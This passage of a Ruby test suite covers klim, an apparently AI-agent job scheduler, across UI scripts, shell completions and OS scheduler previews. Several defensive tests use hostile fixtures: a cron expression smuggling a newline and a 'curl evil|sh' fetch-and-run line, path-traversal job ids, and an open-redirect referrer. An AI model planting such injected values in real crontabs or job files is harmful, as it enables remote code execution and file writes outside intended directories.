      assert_equal "my-job", slug_result["afterNameEdit"], "auto-slug must keep following name edits"
      assert_equal "custom-id", slug_result["afterManualId"], "manual id edits must stop auto-slug"

      %w[success partial].each do |mode|
        out, err, status = Open3.capture3("node", harness_path, validity_code, slug_code, create_code, mode)
        assert_predicate status, :success?, "node harness failed: #{err}"
        result = JSON.parse(out)
        assert_equal "1", result["body"]["confirm_workspace_mode"], mode
        suggested_ids = result["body"]["jobs"].map { |job| job["id"] }
        assert_equal ["suggested-write"], suggested_ids
        if mode == "success"
          assert_equal ["suggested-write"], result["options"]
          assert_equal ["suggested-write"], result["steps"]
          assert_includes result["status"], "suggested-write"
        else
          assert_equal ["saved-one"], result["options"], "partial successes must be adopted"
          assert_equal ["suggested-write"], result["steps"]
          assert_includes result["status"], "one failed"
          assert_includes result["status"], "saved-one"
          assert_includes result["statusClass"], "error"
        end
      end
    end
  end

  def test_app_js_prompt_slug_consent_validity_and_dynamic_step_validation
    app_js = File.read(File.expand_path("../public/app.js", __dir__))
    slice = lambda do |start_marker, end_marker, start_from = 0|
      from = app_js.index(start_marker, start_from)
      to = app_js.index(end_marker, from)
      assert from && to && from < to, "app.js snippet not found: #{start_marker}"
      app_js[from...to]
    end

    validity_code = slice.call("  function clearFieldValidity(field, notify) {", "  // 1. Format <time data-iso=")
    turkish_code = slice.call("  // 8. Turkish native validation messages", "  // 9. Confirm dialogs")
    consent_code = slice.call("    function syncWorkspaceConsent(userChanged) {", "    var wsModeSel = document.getElementById(\"workspace_mode\");")
    prompt_slug_code = slice.call("  // 13. Prompt form: title -> id slug while creating, AI draft fill.", "  // 14. Script form: templates, bash syntax check, AI draft fill.")

    harness = <<~JS
      var validityCode = process.argv[2];
      var turkishCode = process.argv[3];
      var consentCode = process.argv[4];
      var promptSlugCode = process.argv[5];
      var mode = process.argv[6];
      global.Event = function (type) { this.type = type; };
      eval(validityCode);

      function makeField(id, value) {
        return {
          id: id, value: value, readOnly: false, checked: false, required: false,
          customValidity: "stale-error", listeners: {},
          setCustomValidity: function (msg) { this.customValidity = msg; },
          addEventListener: function (event, fn) { this.listeners[event] = fn; },
          dispatchEvent: function (e) {
            if (this.listeners[e.type]) this.listeners[e.type](e);
            return true;
          },
          getAttribute: function (name) { return this.attrs ? this.attrs[name] : null; }
        };
      }

      if (mode === "prompt-slug") {
        var titleInput = makeField("title", "My Prompt");
        var idInput = makeField("id", "");
        var form = { getAttribute: function () { return "true"; } };
        global.document = { getElementById: function (id) {
          return { "prompt-form": form, "title": titleInput, "id": idInput }[id] || null;
        } };
        global.window = { klimSlugify: function (text) {
          return String(text || "").toLowerCase().replace(/[^a-z0-9]+/g, "-").replace(/^-+|-+$/g, "");
        } };
        var idFromAi = false;
        global.bindAiDraft = function () {};
        eval(promptSlugCode);
        initPromptForm();
        titleInput.dispatchEvent(new Event("input"));
        var first = { id: idInput.value, validity: idInput.customValidity };
        titleInput.value = "Second Title";
        titleInput.dispatchEvent(new Event("input"));
        first.afterEdit = idInput.value;
        process.stdout.write(JSON.stringify(first));
      } else if (mode === "consent") {
        var wsEl = makeField("workspace_mode", "read_only");
        var box = { hidden: false, classList: { toggle: function () {} },
                    attrs: { "data-msg-write": "Write warning", "data-label-write": "I agree" },
                    getAttribute: function (name) { return this.attrs[name] || ""; } };
        var textEl = { textContent: "" };
        var labelEl = { textContent: "" };
        var checkEl = makeField("confirm_workspace_mode", "");
        global.document = { getElementById: function (id) {
          return { "workspace_mode": wsEl, "workspace-consent-box": box,
                   "workspace-consent-text": textEl, "workspace-consent-label": labelEl,
                   "confirm_workspace_mode": checkEl }[id] || null;
        } };
        var WORKSPACE_RANK = { read_only: 0, worktree_write: 1, worktree_autonomous: 2 };
        eval(consentCode);
        syncWorkspaceConsent(false);
        var readOnly = { validity: checkEl.customValidity, hidden: box.hidden, required: checkEl.required };
        checkEl.customValidity = "stale-error";
        wsEl.value = "worktree_write";
        syncWorkspaceConsent(true);
        readOnly.writeValidity = checkEl.customValidity;
        readOnly.writeRequired = checkEl.required;
        process.stdout.write(JSON.stringify(readOnly));
      } else {
        var listeners = {};
        global.document = {
          addEventListener: function (event, fn) { listeners[event] = fn; }
        };
        function t(key) { return key === "ui.js.validation_value_missing" ? "Lütfen bu alanı doldurun." : key; }
        eval(turkishCode);
        initTurkishValidation();
        var dynamicSelect = makeField("chain-step-select-1", "");
        dynamicSelect.validity = { valueMissing: true };
        listeners.invalid({ target: dynamicSelect });
        var invalidMsg = dynamicSelect.customValidity;
        listeners.input({ target: dynamicSelect });
        process.stdout.write(JSON.stringify({
          listeners: Object.keys(listeners),
          invalidMsg: invalidMsg,
          afterInput: dynamicSelect.customValidity
        }));
      }
    JS

    prompt = run_node_harness(harness, validity_code, turkish_code, consent_code, prompt_slug_code, "prompt-slug")
    assert_equal "my-prompt", prompt["id"]
    assert_equal "", prompt["validity"]
    assert_equal "second-title", prompt["afterEdit"], "prompt auto-slug must keep following title edits"

    consent = run_node_harness(harness, validity_code, turkish_code, consent_code, prompt_slug_code, "consent")
    assert_equal "", consent["validity"], "switching to read_only must clear stale custom validity"
    assert_equal true, consent["hidden"]
    assert_equal false, consent["required"]
    assert_equal "", consent["writeValidity"], "switching to a consent mode must clear stale validity too"
    assert_equal true, consent["writeRequired"]

    dynamic = run_node_harness(harness, validity_code, turkish_code, consent_code, prompt_slug_code, "dynamic-validation")
    assert_includes dynamic["listeners"], "invalid"
    assert_equal "Lütfen bu alanı doldurun.", dynamic["invalidMsg"], "cloned chain-step selects must get localized invalid messages"
    assert_equal "", dynamic["afterInput"]
  end

  def test_app_js_polling_baseline_and_repo_inspect_errors
    app_js = File.read(File.expand_path("../public/app.js", __dir__))
    slice = lambda do |start_marker, end_marker|
      from = app_js.index(start_marker)
      to = app_js.index(end_marker, from)
      assert from && to && from < to, "app.js snippet not found: #{start_marker}"
      app_js[from...to]
    end

    poll_code = slice.call("  // 7. Adaptive live polling on the dashboard.", "  // 8. Turkish native validation messages")
    inspect_code = slice.call("    function inspectRepo() {", "    function pickLocalRepo() {")

    harness = <<~JS
      var pollCode = process.argv[2];
      var inspectCode = process.argv[3];
      var mode = process.argv[4];
      var state = JSON.parse(process.argv[5]);
      var origSetTimeout = global.setTimeout;
      var captured = { reloaded: false, delays: [] };

      if (mode.indexOf("poll-") === 0) {
        global.document = {
          body: { dataset: { page: "dashboard" } },
          hidden: false,
          activeElement: null,
          getElementById: function (id) {
            if (id === "dashboard-poll-state") return {
              getAttribute: function (name) {
                var key = name.replace(/^data-/, "");
                return state.rendered[key] === undefined ? null : String(state.rendered[key]);
              }
            };
            return null;
          }
        };
        global.window = { location: { reload: function () { captured.reloaded = true; } } };
        global.fetch = function () {
          return Promise.resolve({ ok: true, json: function () { return Promise.resolve(state.api); } });
        };
        global.setTimeout = function (fn, delay) {
          captured.delays.push(delay);
          captured.next = fn;
          return 1;
        };
        global.clearTimeout = function () {};
        eval(pollCode);
        initLivePolling();
        captured.next();
        origSetTimeout(function () {
          global.setTimeout = origSetTimeout;
          process.stdout.write(JSON.stringify(captured));
        }, 0);
      } else {
        var el = { className: "", textContent: "" };
        var i18n = {
          enterDir: "Enter a dir", checkingRepo: "Checking",
          dirMissing: "Directory not found: ", notGitRepo: "Not git",
          repoOk: "Repo OK", branch: "branch", tree: "tree",
          dirty: "dirty", clean: "clean",
          repoReqFail: "Repository verification request failed."
        };
        global.document = { getElementById: function (id) {
          if (id === "repo_dir") return { value: "/some/path" };
          if (id === "repo-status") return el;
          return null;
        } };
        global.fetch = function () {
          return Promise.resolve({ ok: mode !== "forbidden", json: function () { return Promise.resolve(state.api); } });
        };
        eval(inspectCode);
        inspectRepo();
        origSetTimeout(function () {
          process.stdout.write(JSON.stringify({ className: el.className, textContent: el.textContent }));
        }, 0);
      }
    JS

    rendered = { "total-runs" => 5, "running-ids" => "job-a", "last-run-at" => "2026-01-01T00:00:00Z" }
    unchanged_state = { "rendered" => rendered, "api" => { "total_runs" => 5, "running_job_ids" => ["job-a"], "last_run_at" => "2026-01-01T00:00:00Z" } }
    unchanged = run_node_harness(harness, poll_code, inspect_code, "poll-unchanged", JSON.generate(unchanged_state))
    assert_equal false, unchanged["reloaded"], "unchanged status must not reload"
    assert_equal [3000, 3000], unchanged["delays"]

    changed_state = { "rendered" => rendered, "api" => { "total_runs" => 6, "running_job_ids" => [], "last_run_at" => "2026-01-01T00:00:03Z" } }
    changed = run_node_harness(harness, poll_code, inspect_code, "poll-changed", JSON.generate(changed_state))
    assert_equal true, changed["reloaded"], "a run completing before the first poll must trigger reload"

    forbidden_state = { "api" => { "ok" => false, "error" => "Path is not a configured local repository." } }
    forbidden = run_node_harness(harness, poll_code, inspect_code, "forbidden", JSON.generate(forbidden_state))
    assert_equal "helper-status text-err", forbidden["className"]
    assert_equal "Path is not a configured local repository.", forbidden["textContent"]

    missing = run_node_harness(harness, poll_code, inspect_code, "missing", JSON.generate({ "api" => { "exists" => false } }))
    assert_equal "helper-status text-err", missing["className"]
    assert_equal "Directory not found: /some/path", missing["textContent"]
    refute_includes missing["textContent"], "undefined"

    ok_state = { "api" => { "exists" => true, "is_git_repo" => true, "branch" => "main", "commit" => { "hash" => "abc123" }, "dirty_tree" => false } }
    ok = run_node_harness(harness, poll_code, inspect_code, "ok", JSON.generate(ok_state))
    assert_equal "helper-status text-ok", ok["className"]
    assert_includes ok["textContent"], "Repo OK"
  end

  def test_render_suggested_jobs_displays_workspace_mode_and_implications
    skip "node is required to test public/app.js" unless host_tool_available?("node")

    app_js = File.read(File.expand_path("../public/app.js", __dir__))
    render_start = app_js.index("    function renderSuggestedJobs(jobs, plannedSteps) {")
    render_end = app_js.index("    function createSuggestedJobs() {")
    assert render_start && render_end && render_start < render_end, "renderSuggestedJobs block not found"
    render_code = app_js[render_start...render_end]

    jobs = [
      { "id" => "ro-job", "name" => "Read job", "agent_type" => "claude", "workspace_mode" => "read_only" },
      { "id" => "write-job", "name" => "Write job", "agent_type" => "codex", "workspace_mode" => "worktree_write" },
      { "id" => "auto-job", "name" => "Auto job", "agent_type" => "agy", "workspace_mode" => "worktree_autonomous" },
      { "id" => "weird-job", "name" => "Weird job", "agent_type" => "gemini", "workspace_mode" => "bogus_mode" }
    ]

    Dir.mktmpdir("klim-js-suggested-jobs-") do |dir|
      harness_path = File.join(dir, "harness.js")
      File.write(harness_path, <<~JS)
        var renderCode = process.argv[2];
        var jobs = JSON.parse(process.argv[3]);
        var labels = {
          "ui.js.suggested_mode_read_only": "Read-only",
          "ui.js.suggested_mode_worktree_write": "Worktree write",
          "ui.js.suggested_mode_worktree_autonomous": "Autonomous",
          "ui.js.suggested_mode_hint_worktree_write": "WRITE IMPLICATION",
          "ui.js.suggested_mode_hint_worktree_autonomous": "AUTONOMOUS IMPLICATION"
        };
        var requestedKeys = [];
        function t(key) { requestedKeys.push(key); return labels[key] || key; }

        function makeEl() {
          return {
            className: "", textContent: "", hidden: false, children: [],
            appendChild: function (child) { this.children.push(child); }
          };
        }
        var list = makeEl();
        var box = makeEl();
        global.document = {
          createElement: function () { return makeEl(); },
          getElementById: function (id) {
            return { "ai-draft-suggested": box, "ai-draft-suggested-list": list }[id] || null;
          }
        };
        var pendingSuggestedJobs = null;
        var pendingPlannedSteps = null;
        eval(renderCode);
        renderSuggestedJobs(jobs, []);

        function texts(el) { return [el.textContent].concat(el.children.map(texts)); }
        function classes(el) { return [el.className].concat(el.children.map(classes)); }
        process.stdout.write(JSON.stringify({
          boxHidden: box.hidden,
          requestedKeys: requestedKeys,
          items: list.children.map(function (item) {
            return { texts: texts(item), classes: classes(item) };
          })
        }));
      JS
      out, err, status = Open3.capture3("node", harness_path, render_code, JSON.generate(jobs))
      assert_predicate status, :success?, "node harness failed: #{err}"
      result = JSON.parse(out)

      refute result["boxHidden"]
      assert_equal 4, result["items"].length
      items = result["items"]
      texts = items.map { |item| item["texts"].flatten.join(" ") }
      classes = items.map { |item| item["classes"].flatten }

      assert_includes texts[0], "Read-only"
      refute_includes texts[0], "WRITE IMPLICATION"
      assert_includes classes[0], "badge badge-neutral"

      assert_includes texts[1], "Worktree write"
      assert_includes texts[1], "WRITE IMPLICATION"
      assert_includes classes[1], "badge badge-warn"

      assert_includes texts[2], "Autonomous"
      assert_includes texts[2], "AUTONOMOUS IMPLICATION"

      assert_includes texts[3], "Read-only", "unknown modes must fall back to read-only"
      refute_includes texts[3], "WRITE IMPLICATION"
      refute_includes texts[3], "bogus_mode"
      refute_includes classes[3].join(" "), "bogus_mode"

      assert_includes result["requestedKeys"], "ui.js.suggested_mode_worktree_write"
      assert_includes result["requestedKeys"], "ui.js.suggested_mode_hint_worktree_write"
    end
  end

  def test_shell_completions_and_dynamic_candidates
    %w[bash zsh fish pwsh powershell].each do |shell|
      code, out, err = run_cli(["completion", shell])
      assert_equal 0, code, "completion #{shell} failed: #{err}"
      refute_empty out
      assert_includes out, "klim"
    end

    # Verify generated bash completion syntax with bash -n
    _code, bash_out, _err = run_cli(["completion", "bash"])
    _o, bash_err, status = Open3.capture3("bash", "-n", stdin_data: bash_out)
    assert_predicate status, :success?, "Generated bash completion has syntax error: #{bash_err}"

    # Verify unsupported shell returns exit code 2
    code, _out, err = run_cli(["completion", "tcsh"])
    assert_equal 2, code
    assert_includes err, "unsupported"

    # Verify dynamic __complete helper
    AuditManager::PromptStore.new(@config).save({
                                                  "id" => "repo-audit",
                                                  "title" => "Repo Audit",
                                                  "content" => "Perform a read-only repository audit."
                                                })
    create_sample_job("sample-local-audit")

    code, out, _err = run_cli(["__complete", "agents"])
    assert_equal 0, code
    assert_equal %w[agy claude codex opencode gemini custom], out.lines.map(&:strip)

    code, out, _err = run_cli(["__complete", "prompts"])
    assert_equal 0, code
    assert_includes out.lines.map(&:strip), "repo-audit"

    code, out, _err = run_cli(["__complete", "jobs"])
    assert_equal 0, code
    assert_includes out.lines.map(&:strip), "sample-local-audit"
  end

  def test_completion_lang_positions_and_value_option_candidates
    bash = AuditManager::Completions.generate("bash")

    # --lang is global and may appear anywhere before `--`.
    assert_equal %w[en tr], bash_completion_candidates(bash, ["klim", "--lang", ""])
    assert_equal %w[en tr], bash_completion_candidates(bash, ["klim", "jobs", "--lang", ""])
    assert_includes bash_completion_candidates(bash, ["klim", "--lang", "tr", ""]), "jobs"
    assert_includes bash_completion_candidates(bash, ["klim", "--lang=tr", ""]), "jobs"
    assert_equal %w[list show create delete enable disable],
                 bash_completion_candidates(bash, ["klim", "jobs", "--lang", "tr", ""])
    assert_includes bash_completion_candidates(bash, ["klim", "jobs", "--lang", "tr", "create", ""]), "--name"

    # Value-taking options own the next token even when they have no candidates.
    %w[--id --name --cron --timeout --title --steps --limit --host --port].each do |flag|
      assert_empty bash_completion_candidates(bash, ["klim", "jobs", "create", flag, ""]),
                   "bash must not offer flags in the value position of #{flag}"
    end
    assert_empty bash_completion_candidates(bash, ["klim", "jobs", "create", "--lang", "tr", "--name", ""])
    assert_equal %w[agy claude], bash_completion_candidates(bash, ["klim", "jobs", "create", "--agent", ""])

    # `--` ends option parsing, including global --lang.
    assert_equal %w[j1 j2], bash_completion_candidates(bash, ["klim", "run", "--", ""])
    assert_empty bash_completion_candidates(bash, ["klim", "run", "--", "-"])
    refute_includes bash_completion_candidates(bash, ["klim", "--", ""]), "--lang"

    if pwsh_completion_available?
      pwsh = AuditManager::Completions.generate("pwsh")
      lines = ["klim --lang ", "klim jobs --lang ", "klim --lang tr ", "klim --lang=tr ",
               "klim jobs --lang tr ", "klim jobs --lang tr create ",
               "klim jobs create --name ", "klim jobs create --lang tr --name ",
               "klim jobs create --agent ", "klim run -- ", "klim -- ",
               *%w[--id --name --cron --timeout --title --steps --limit --host --port].map do |flag|
                 "klim jobs create #{flag} "
               end]
      results = pwsh_completion_candidates(pwsh, lines)

      assert_equal %w[en tr], results["klim --lang "]
      assert_equal %w[en tr], results["klim jobs --lang "]
      assert_includes results["klim --lang tr "], "jobs"
      assert_includes results["klim --lang=tr "], "jobs"
      assert_equal %w[list show create delete enable disable], results["klim jobs --lang tr "]
      assert_includes results["klim jobs --lang tr create "], "--name"
      assert_equal %w[agy claude], results["klim jobs create --agent "]
      assert_equal %w[j1 j2], results["klim run -- "]
      assert_empty results["klim -- "]
      %w[--id --name --cron --timeout --title --steps --limit --host --port].each do |flag|
        assert_empty results["klim jobs create #{flag} "],
                     "pwsh must not offer flags in the value position of #{flag}"
      end
      assert_empty results["klim jobs create --lang tr --name "]
    end

    refute_includes AuditManager::Completions.generate("zsh"), "lang_offset"
    assert_includes AuditManager::Completions.generate("fish"), "__fish_klim_use_subcommand"
  end

  def test_zsh_completion_lang_and_double_dash_behavior
    skip "zsh is not available" unless zsh_completion_available?

    zsh = AuditManager::Completions.generate("zsh")
    assert_includes zsh_completion_behavior(zsh, ["klim", "--lang", ""]), "DESCRIBE:locale:en tr"
    assert_includes zsh_completion_behavior(zsh, ["klim", "jobs", "--lang", ""]), "DESCRIBE:locale:en tr"
    assert_includes zsh_completion_behavior(zsh, ["klim", "--lang", "tr", ""]).join("\n"),
                    "--lang:Set locale (en, tr)"
    assert_includes zsh_completion_behavior(zsh, ["klim", "--lang=tr", ""]).join("\n"),
                    "--lang:Set locale (en, tr)"
    assert_includes zsh_completion_behavior(zsh, ["klim", "jobs", "--lang", "tr", ""]),
                    "DESCRIBE:jobs subcommand:list show create delete enable disable"
    assert_empty zsh_completion_behavior(zsh, ["klim", "--", ""])
  end

  def test_fish_completion_lang_and_double_dash_behavior
    skip "fish is not available" unless fish_completion_available?

    fish = AuditManager::Completions.generate("fish")
    assert_equal %w[en tr], fish_completion_candidates(fish, "klim --lang ")
    assert_equal %w[en tr], fish_completion_candidates(fish, "klim jobs --lang ")
    assert_equal %w[en tr], fish_completion_candidates(fish, "klim jobs create --lang ")
    assert_includes fish_completion_candidates(fish, "klim --lang tr "), "jobs"
    assert_includes fish_completion_candidates(fish, "klim --lang=tr "), "jobs"
    jobs_subcommands = fish_completion_candidates(fish, "klim jobs --lang tr ")
    %w[create delete disable enable list show].each do |subcommand|
      assert_includes jobs_subcommands, subcommand
    end
    refute_includes fish_completion_candidates(fish, "klim -- "), "--lang"
    assert_empty fish_completion_candidates(fish, "klim jobs create --lang tr --name ")
  end

  def test_platform_data_dir_resolution
    # Explicit env overrides take precedence
    assert_equal File.expand_path("/tmp/custom-klim"),
                 AuditManager::Platform.default_data_dir(
                   env: { "KLIM_DATA_DIR" => "/tmp/custom-klim", "AUDIT_DATA_DIR" => "/tmp/legacy" },
                   host_os: "linux-gnu"
                 )
    assert_equal File.expand_path("/tmp/legacy"),
                 AuditManager::Platform.default_data_dir(
                   env: { "AUDIT_DATA_DIR" => "/tmp/legacy" },
                   host_os: "linux-gnu"
                 )

    # Linux XDG_DATA_HOME & fallback
    assert_equal "/xdg/data/klim",
                 AuditManager::Platform.default_data_dir(
                   env: { "XDG_DATA_HOME" => "/xdg/data", "HOME" => "/home/u" },
                   host_os: "x86_64-linux"
                 )
    assert_equal "/home/u/.local/share/klim",
                 AuditManager::Platform.default_data_dir(
                   env: { "HOME" => "/home/u" },
                   host_os: "x86_64-linux"
                 )

    # macOS Application Support
    assert_equal "/Users/u/Library/Application Support/klim",
                 AuditManager::Platform.default_data_dir(
                   env: { "HOME" => "/Users/u" },
                   host_os: "arm64-darwin23"
                 )

    # Windows LOCALAPPDATA & APPDATA fallback
    assert_equal "C:/Users/u/AppData/Local/klim",
                 AuditManager::Platform.default_data_dir(
                   env: { "LOCALAPPDATA" => "C:/Users/u/AppData/Local" },
                   host_os: "x64-mingw-ucrt"
                 )
    assert_equal "C:/Users/u/AppData/Roaming/klim",
                 AuditManager::Platform.default_data_dir(
                   env: { "APPDATA" => "C:/Users/u/AppData/Roaming" },
                   host_os: "x64-mingw-ucrt"
                 )
  end

  def test_multi_platform_scheduler_previews
    @config.bootstrap!
    create_sample_job("sample-local-audit")

    # Linux crontab
    linux_sched = AuditManager::Scheduler.new(@config, os: :linux)
    assert_equal :crontab, linux_sched.backend
    linux_prev = linux_sched.preview
    assert linux_prev[:ok]
    assert_includes linux_prev[:stdout], "# BEGIN KLIM MANAGED BLOCK"
    assert_includes linux_prev[:stdout], "KLIM_DATA_DIR=#{@config.data_dir}"
    assert_includes linux_prev[:stdout], "sample-local-audit"

    # macOS launchd plist
    mac_sched = AuditManager::Scheduler.new(@config, os: :macos)
    assert_equal :launchd, mac_sched.backend
    mac_prev = mac_sched.preview
    assert mac_prev[:ok], mac_prev[:stderr]
    assert_includes mac_prev[:stdout], "<key>Label</key>"
    assert_includes mac_prev[:stdout], "io.klim.sample-local-audit"
    assert_includes mac_prev[:stdout], "<key>StartCalendarInterval</key>"
    assert_includes mac_prev[:stdout], "<key>Hour</key>"

    # Windows Task Scheduler (schtasks)
    win_sched = AuditManager::Scheduler.new(@config, os: :windows)
    assert_equal :task_scheduler, win_sched.backend
    win_prev = win_sched.preview
    assert win_prev[:ok], win_prev[:stderr]
    assert_includes win_prev[:stdout], "schtasks /Create /F /TN \\Klim\\klim-job-sample-local-audit"
    assert_includes win_prev[:stdout], "/SC DAILY /ST 02:00"

    # Verify cron-to-schtasks mapping for interval and weekday schedules
    minute_args = win_sched.build_schtasks_create_args("id" => "m15", "cron_expr" => "*/15 * * * *")
    assert_includes minute_args, "MINUTE"
    assert_includes minute_args, "15"

    weekly_args = win_sched.build_schtasks_create_args("id" => "wk", "cron_expr" => "0 9 * * 1-5")
    assert_includes weekly_args, "WEEKLY"
    assert_includes weekly_args, "MON,TUE,WED,THU,FRI"
    assert_includes weekly_args, "09:00"
  end

  def test_scheduler_linux_block_rejects_newline_bearing_cron_expr
    # Stored cron_expr is hand-editable jobs.json data; the Linux block
    # must never emit it raw or a newline injects extra crontab lines
    # into the installed block. Invalid shapes fall back to the default
    # schedule; valid expressions render unchanged.
    jobs = [
      { "id" => "evil1", "name" => "Evil", "enabled" => true, "cron_expr" => "0 2 * * *\n* * * * * curl evil|sh #", "source_type" => "prompt", "agent_type" => "agy" },
      { "id" => "good1", "name" => "Good", "enabled" => true, "cron_expr" => "*/30 * * * *", "source_type" => "prompt", "agent_type" => "agy" }
    ]
    File.write(File.join(@data_dir, "jobs.json"), JSON.generate(jobs))

    block = AuditManager::Scheduler.new(@config, os: :linux).preview[:stdout]
    refute_includes block, "curl evil"
    assert_equal 6, block.lines.count
    assert_includes block, "#{AuditManager::Config::DEFAULT_CRON_EXPR} "
    assert_includes block, "*/30 * * * * "
  end

  def test_scheduler_escapers_preserve_backslashes_and_escape_meta_characters
    linux = AuditManager::Scheduler.new(@config, os: :linux)

    # crontab: '%' is a newline delimiter, but backslash is only special
    # immediately before '%', so existing backslashes must survive intact.
    assert_equal "a\\\\%b\\%", linux.send(:escape_cron_percent, "a\\%b%")
    assert_equal "100\\% && 200\\%", linux.send(:escape_cron_percent, "100% && 200%")
    # Cross-encoding input must fail closed, never pass '%' through unescaped.
    assert_raises(Encoding::CompatibilityError) do
      linux.send(:escape_cron_percent, "%a%".encode("UTF-16LE"))
    end

    # cmd.exe: no backslash escapes; quotes are doubled. A literal '%'
    # cannot be preserved at the command line (schtasks /TR runs cmd.exe /c,
    # not a batch file), so it must be rejected rather than silently doubled.
    win = AuditManager::Scheduler.new(@config, os: :windows)
    assert_equal '"say ""hi"""', win.send(:windows_quote_arg, 'say "hi"')
    %w[a&b a|b a<b a>b (a) a^b].each do |tok|
      assert_equal "\"#{tok}\"", win.send(:windows_quote_arg, tok), "expected cmd metacharacter token #{tok.inspect} to be quoted"
    end
    err = assert_raises(AuditManager::ValidationError) do
      win.send(:windows_quote_arg, "100%")
    end
    assert_includes err.message, "percent"
    err = assert_raises(AuditManager::ValidationError) do
      win.send(:windows_env_assignment, "DIR", 'C:\data\100%')
    end
    assert_includes err.message, "percent"
    refute_includes win.send(:windows_quote_arg, 'say "hi"'), '\\"'
  end

  def test_scheduler_macos_preview_skips_path_traversal_ids
    # Stored ids are hand-editable jobs.json/chains.json data; the macOS
    # preview/install path builder must re-apply the save-time id allowlist
    # so an id like "x/../../evil" cannot escape the LaunchAgents dir.
    # Invalid items are skipped and reported; valid items still render.
    jobs = [
      { "id" => "x/../../evil", "name" => "Evil", "enabled" => true, "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" },
      { "id" => "good1", "name" => "Good", "enabled" => true, "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" }
    ]
    File.write(File.join(@data_dir, "jobs.json"), JSON.generate(jobs))
    chains = [
      { "id" => "y/../../evilchain", "name" => "EvilChain", "enabled" => true, "cron_expr" => "0 2 * * *", "steps" => ["good1"] },
      { "id" => "goodchain", "name" => "GoodChain", "enabled" => true, "cron_expr" => "0 2 * * *", "steps" => ["good1"] }
    ]
    File.write(File.join(@data_dir, "chains.json"), JSON.generate(chains))

    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    preview = scheduler.preview

    refute preview[:ok]
    assert_equal 1, preview[:exit_code]
    refute_includes preview[:stdout], "../../evil"
    refute_includes preview[:stdout], "io.klim.x"
    assert_includes preview[:stdout], "io.klim.good1.plist"
    assert_includes preview[:stdout], "io.klim.chain.goodchain.plist"
    assert_includes preview[:stderr], "x/../../evil"
    assert_includes preview[:stderr], "y/../../evilchain"

    launch_agents_dir = File.expand_path(scheduler.send(:launch_agents_dir))
    preview[:stdout].each_line do |line|
      next unless line.start_with?("# ")

      path = File.expand_path(line.sub(/\A# /, "").strip)
      assert path.start_with?("#{launch_agents_dir}#{File::SEPARATOR}"), "plist path escaped LaunchAgents: #{path}"
    end

    # install_macos! shares this helper, so the write sink is covered too.
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "x/../../evil" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "y/../../evilchain" }, :chain)
    refute_nil scheduler.send(:launchd_plist_path, { "id" => "good1" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => nil }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => 123 }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "a\nb" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "-x" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "a\\b" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "/abs/path" }, :job)

    # When every scheduled item is skipped, stdout distinguishes "none
    # enabled" from "none valid" while stderr/exit_code report the skips.
    File.write(File.join(@data_dir, "jobs.json"), JSON.generate([
                                                                  { "id" => "x/../../evil", "name" => "Evil", "enabled" => true, "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" }
                                                                ]))
    File.write(File.join(@data_dir, "chains.json"), JSON.generate([
                                                                    { "id" => "y/../../evilchain", "name" => "EvilChain", "enabled" => true, "cron_expr" => "0 2 * * *", "steps" => ["x/../../evil"] }
                                                                  ]))

    all_invalid = AuditManager::Scheduler.new(@config, os: :macos).preview
    refute all_invalid[:ok]
    assert_equal 1, all_invalid[:exit_code]
    assert_includes all_invalid[:stdout], "No valid enabled jobs or chains"
    refute_includes all_invalid[:stdout], "evil"
    assert_includes all_invalid[:stderr], "x/../../evil"
    assert_includes all_invalid[:stderr], "y/../../evilchain"
  end

  def test_doctor_command_and_bootstrap_prompt_defaults
    @config.bootstrap!
    assert_empty AuditManager::JobStore.new(@config).all
    assert_empty AuditManager::PromptStore.new(@config).all

    code, out, err = run_cli(["doctor", "--json"])
    assert_equal 0, code, err
    doc = JSON.parse(out)
    assert_equal AuditManager::VERSION, doc["version"]
    assert_equal true, doc["data_dir_writable"]
    assert_includes %w[linux macos windows], doc["platform"]
    assert_includes %w[crontab launchd task_scheduler], doc["scheduler_backend"]
  end

  def test_cli_doctor_exits_one_when_data_dir_is_unwritable
    @config.bootstrap!
    File.stub(:writable?, false) do
      code, out, err = run_cli(["doctor", "--json"])
      assert_equal 1, code, err
      assert_equal false, JSON.parse(out)["data_dir_writable"]
    end
  end

  def test_i18n_canonical_en_and_tr_switching
    # Canonical default locale is English
    assert_equal "en", AuditManager::I18n.locale
    assert_equal "Multi-Repo Job Dashboard", AuditManager::I18n.t("ui.dashboard.heading")
    assert_equal "Çoklu Repo İş Paneli", AuditManager::I18n.t("ui.dashboard.heading", locale: "tr")
    assert_equal "unknown.key", AuditManager::I18n.t("unknown.key")

    # Web UI defaults to English
    get "/"
    assert_equal 200, last_response.status
    assert_includes last_response.body, '<html lang="en"'
    assert_includes last_response.body, "Multi-Repo Job Dashboard"

    # Web UI switches to Turkish via ?lang=tr
    get "/?lang=tr"
    assert_equal 200, last_response.status
    assert_includes last_response.body, '<html lang="tr"'
    assert_includes last_response.body, "Çoklu Repo İş Paneli"

    # Switching back via /lang/en redirects and sets cookie; blocks protocol-relative open redirect
    get "/lang/en", {}, { "HTTP_REFERER" => "https://evil.example//attacker.example/phish" }
    assert_equal 302, last_response.status
    assert_equal "http://127.0.0.1/", last_response.headers["Location"]
    get "/"
    assert_includes last_response.body, '<html lang="en"'

    # PromptStore starts empty regardless of locale (no built-in prompts seeded)
    tr_data = File.join(@tmp_dir, "data_tr")
    tr_cfg = AuditManager::Config.new(data_dir: tr_data)
    AuditManager::I18n.with_locale("tr") do
      assert_empty AuditManager::PromptStore.new(tr_cfg).all
    end

    en_data = File.join(@tmp_dir, "data_en")
    en_cfg = AuditManager::Config.new(data_dir: en_data)
    AuditManager::I18n.with_locale("en") do
      assert_empty AuditManager::PromptStore.new(en_cfg).all
    end
  end

  def test_i18n_detect_from_accept_language_respects_quality_values
    detect = AuditManager::I18n.method(:detect_from_accept_language)

    # q=0 means explicitly unacceptable; the highest-ranked supported locale wins.
